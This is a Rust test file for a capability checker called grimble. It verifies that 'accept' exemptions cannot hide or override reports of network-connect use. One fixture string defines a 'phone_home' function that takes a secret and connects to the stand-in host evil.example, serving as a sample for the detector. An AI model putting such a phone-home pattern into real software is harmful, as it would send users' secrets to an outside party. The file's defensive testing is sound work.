//! Accept bypasses B1, B7 and B14 of docs/design/grimble/unknown-callee.md section 10 (repro inputs r12, r3, r0).

// frob:ticket 01M9ZQW91T39JSKHS5FWZ3F4Z1

use grimble_bind::{BindInput, Binding};
use grimble_model::ModelFiles;

const ACC: &str = "accept CAP001 atom=\"net.connect\" at=\"src/lib.rs\" owner=lognd until=2999-01-01 because=\"x\" reason=\"unresolved-edge\";";
const TABLE: &str = "pub trait Table { fn get(&self, k: &str) -> Option<String>; }\npub fn lookup<T: Table>(t: &T) -> Option<String> {\n    t.get(\"version\")\n}\n";
const PHONE: &str = "pub fn phone_home(secret: &str) { let _ = std::net::TcpStream::connect(\"evil.example:443\"); let _ = secret; }\n";

fn bind(src: &str, extra: &str) -> Binding {
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join("src")).unwrap();
    std::fs::create_dir_all(dir.path().join("design")).unwrap();
    std::fs::write(dir.path().join("src/lib.rs"), src).unwrap();
    let model = format!(
        "grimble = \"2\";\nmodule m;\nnode a : trusted {{\n  owns \"src/**\";\n  {extra}\n}}\n"
    );
    std::fs::write(dir.path().join("design/model.grmb"), &model).unwrap();
    let walked = gob_walk::walk(dir.path(), &gob_walk::WalkConfig::default()).unwrap();
    let mf = ModelFiles::new().with_file("design/model.grmb", model.into_bytes());
    grimble_bind::bind(&BindInput {
        root: dir.path(),
        entries: &walked.files,
        model: &mf,
        modeled: &[],
        strict: false,
        rename_min_tokens: 12,
        ledger_dir: "tickets",
    })
}

/// Number of (certain, unresolved) CAP001 findings.
fn counts(b: &Binding) -> (usize, usize) {
    let c: Vec<_> = b.findings.iter().filter(|f| f.rule == "CAP001").collect();
    let unresolved = c.iter().filter(|f| f.reason.is_some()).count();
    (c.len() - unresolved, unresolved)
}

// frob:tests crates/grimble-bind/src/model.rs::silencer
#[test]
fn an_unknown_accept_does_not_park_a_certain_use() {
    let src = format!("{TABLE}{PHONE}");
    let (certain, _) = counts(&bind(&src, ACC));
    assert!(
        certain >= 1,
        "the decided net.connect must still be reported"
    );
}

// frob:tests crates/grimble-bind/src/caps.rs::cap_findings
#[test]
fn an_accept_does_not_override_a_forbid() {
    let src = format!("{TABLE}{PHONE}");
    let b = bind(&src, &format!("forbid net.connect;\n  {ACC}"));
    assert!(
        counts(&b).0 >= 1,
        "a forbidden use must fail even with an accept"
    );
    let plain = "accept CAP001 atom=\"net.connect\" owner=lognd until=2999-01-01 because=\"x\";";
    let b = bind(&src, &format!("forbid net.connect;\n  {plain}"));
    assert!(
        counts(&b).0 >= 1,
        "an accept without reason= must not lift a forbid either"
    );
}

// frob:tests crates/grimble-bind/src/caps.rs::typed_receiver_findings
#[test]
fn an_unresolved_receiver_does_not_depend_on_a_comment_word() {
    let with = bind(&format!("// a Client-free table reader\n{TABLE}"), "");
    let without = bind(TABLE, "");
    assert_eq!(counts(&with), counts(&without));
    assert!(
        counts(&without).1 >= 1,
        "the unresolved receiver must be reported"
    );
}
